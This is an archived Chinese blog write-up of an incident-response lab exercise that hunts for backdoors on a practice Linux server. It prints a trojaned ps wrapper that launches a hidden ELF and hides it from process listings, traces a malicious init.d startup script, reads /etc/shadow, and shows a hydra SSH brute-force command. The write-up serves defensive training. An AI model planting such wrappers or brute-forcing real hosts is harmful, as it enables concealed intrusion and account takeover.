---
title: 应急响应-服务器后门程序排查
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2025/04/19/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%90%8E%E9%97%A8%E7%A8%8B%E5%BA%8F%E6%8E%92%E6%9F%A5
published_at: '2025-04-19'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags: []
summary: 简介123456账户：root 密码：p@ssw0rd1231.找出黑客植入到系统中的二进制木马程序，并将木马程序的名称作为Flag值（若存在多个提交时使用英文逗号隔开，例如bin,sbin,...）提交；2.找出被黑客修改的系统默认指令，并将被修改的指令里最后一个单词作为Flag值提交；3.找出被黑客替换的系统指令，...
license: 版权归原作者所有
content_hash: sha256:33973fa6e1c8e89b0047b508e3754e975a78fa66426d5e0f204f2c16f5a53a61
---

> **原文标题**：应急响应-服务器后门程序排查
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2025/04/19/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%90%8E%E9%97%A8%E7%A8%8B%E5%BA%8F%E6%8E%92%E6%9F%A5>
> **发布日期**：2025-04-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
账户：root 密码：p@ssw0rd123
1.找出黑客植入到系统中的二进制木马程序，并将木马程序的名称作为Flag值（若存在多个提交时使用英文逗号隔开，例如bin,sbin,...）提交；
2.找出被黑客修改的系统默认指令，并将被修改的指令里最后一个单词作为Flag值提交；
3.找出被黑客替换的系统指令，并将其绝对路径作为Flag值提交；
4.找出被黑客修改的服务配置文件，将文件的md5值前四位作为Flag值提交；
5.找出系统中的弱口令账号，将该账号的用户名及密码作为Flag值(用户名和密码之间用英文冒号隔开，例如：root:toor)提交。
```

### 1.找出黑客植入到系统中的二进制木马程序，并将木马程序的名称作为Flag值（若存在多个提交时使用英文逗号隔开，例如bin,sbin,…）提交；

`history`

![image-20250419120743623](./images/01.webp)

```
4  cat /etc/init.d/cpuspeed
5  cat /home/guest/.zshrc_history
```

> cpuspeed在/etc/init.d(Linux的开机自启目录下)

![image-20250419121232728](./images/02.webp)

```
/etc/init.d/cpuspeed文件 => 调用/home/guest/.zshrc_history => 执行/home/redflag/.shell.elf
```

![image-20250419122118808](./images/03.webp)

![image-20250419122343746](./images/04.webp)

> 在/home/guest目录下发现ps文件，使用file命令查看文件类型为ELF 64-bit的可执行文件，我们为其赋予执行权限，发现为系统的ps命令，当使用环境变量执行ps命令的时候，发现了异常。其在/usr/bin/ps文件中执行centos_core.elf文件发现权限不够。

显然可知 原环境变量的ps已经被替换了

![image-20250419122619198](./images/05.webp)

![image-20250419122654866](./images/06.webp)

```
在/usr/bin/ps命令下发现这里执行了centos_core.elf文件，而elf文件大多数都是由msfvenom生成的反弹shell木马
故恶意程序为centos_core.elf
.shell.elf,centos_core.elf
```

### 2.找出被黑客修改的系统默认指令，并将被修改的指令里最后一个单词作为Flag值提交；

> 据题1得，系统指令ps被替换 最后一个单词为bash

```bash
#!/bin/bash
/centos_core.elf & /.hide_command/ps |grep -v "shell" | grep -v "centos_core" | grep "bash"
```

### 3.找出被黑客替换的系统指令，并将其绝对路径作为Flag值提交；

> 据题1得，系统指令ps被替换绝对路径为/usr/bin/ps

### 4.找出被黑客修改的服务配置文件，将文件的md5值前四位作为Flag值提交；

![image-20250419123949498](./images/07.webp)

> 使用ss -tnl查看本机开放端口，当我们发现3306端口对外监听，
>
> 查看/etc/my.cnf文件，
>
> 发现添加配置secure_file_priv的值为/var/www/html，而该配置项控制的是mysql是否能读写系统文件。故而修改的配置文件为my.cnf

```
md5sum /etc/my.cnf
a870a4cdbf58a62956fab97aa3f60daa  /etc/my.cnf
a870
```

### 5.找出系统中的弱口令账号，将该账号的用户名及密码作为Flag值(用户名和密码之间用英文冒号隔开，例如：root:toor)提交。

> ss -tnl查看网站开放的端口，发现ftp和ssh都是对外开放
>
> 爆破题有些无语

![image-20250419135049753](./images/08.webp)

`cat /etc/shadow`

![image-20250419133909208](./images/09.webp)

`hydra -l admin -p /usr/share/wordlists/rockyou.txt ssh://192.168.36.151 -t 50 -f`

![image-20250419134828931](./images/10.webp)

![image-20250419135448581](./images/11.webp)

```
只有rockyou.txt中存在，且爆破中，正确密码也不一定成功爆破出来
admin:aaaaab
```
